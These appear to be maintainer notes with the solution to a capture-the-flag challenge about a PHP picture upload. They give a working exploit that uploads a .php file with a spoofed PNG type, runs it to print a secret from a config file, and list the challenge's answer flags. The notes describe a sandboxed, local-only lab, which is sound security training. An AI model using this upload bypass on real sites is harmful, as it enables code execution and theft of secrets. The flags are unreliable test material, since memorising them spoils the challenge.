# Maintainer notes

## Solution

``` bash
printf '<?php require "/srv/private/config.php"; echo RECEIPT_KEY;' > /tmp/code.php
curl -s -F 'picture=@/tmp/code.php;type=image/png' http://127.0.0.1:8080/upload
curl -s http://127.0.0.1:8080/pictures/code.php
curl -s http://127.0.0.1:8080/uploads
```

-   `accepted-upload`: `HACKIN{98af17dbec41a6e6a2f0d597b0fc4357}` in the answer to a `.php` upload with a declared PNG type.
-   `run-upload`: `HACKIN{76baa5fdc560512a166c6a1ab9132a1b}` in `/srv/private/config.php`, printed by the uploaded file.
-   `scanner-note`: `HACKIN{4330b5fabd127fa4f82e9ea495bfd23d}` in the list, shown when a file is not a `.png`.

## Security note

The keys and tags are made up. The check reads the declared type, and the
pictures folder is in the document root of PHP's built-in server, which runs the
files there. The server listens on 127.0.0.1 in the container, with a read-only root
filesystem, no capabilities, and no network route. The defensive partner for
this weakness is `advanced-php-members-area-001`.
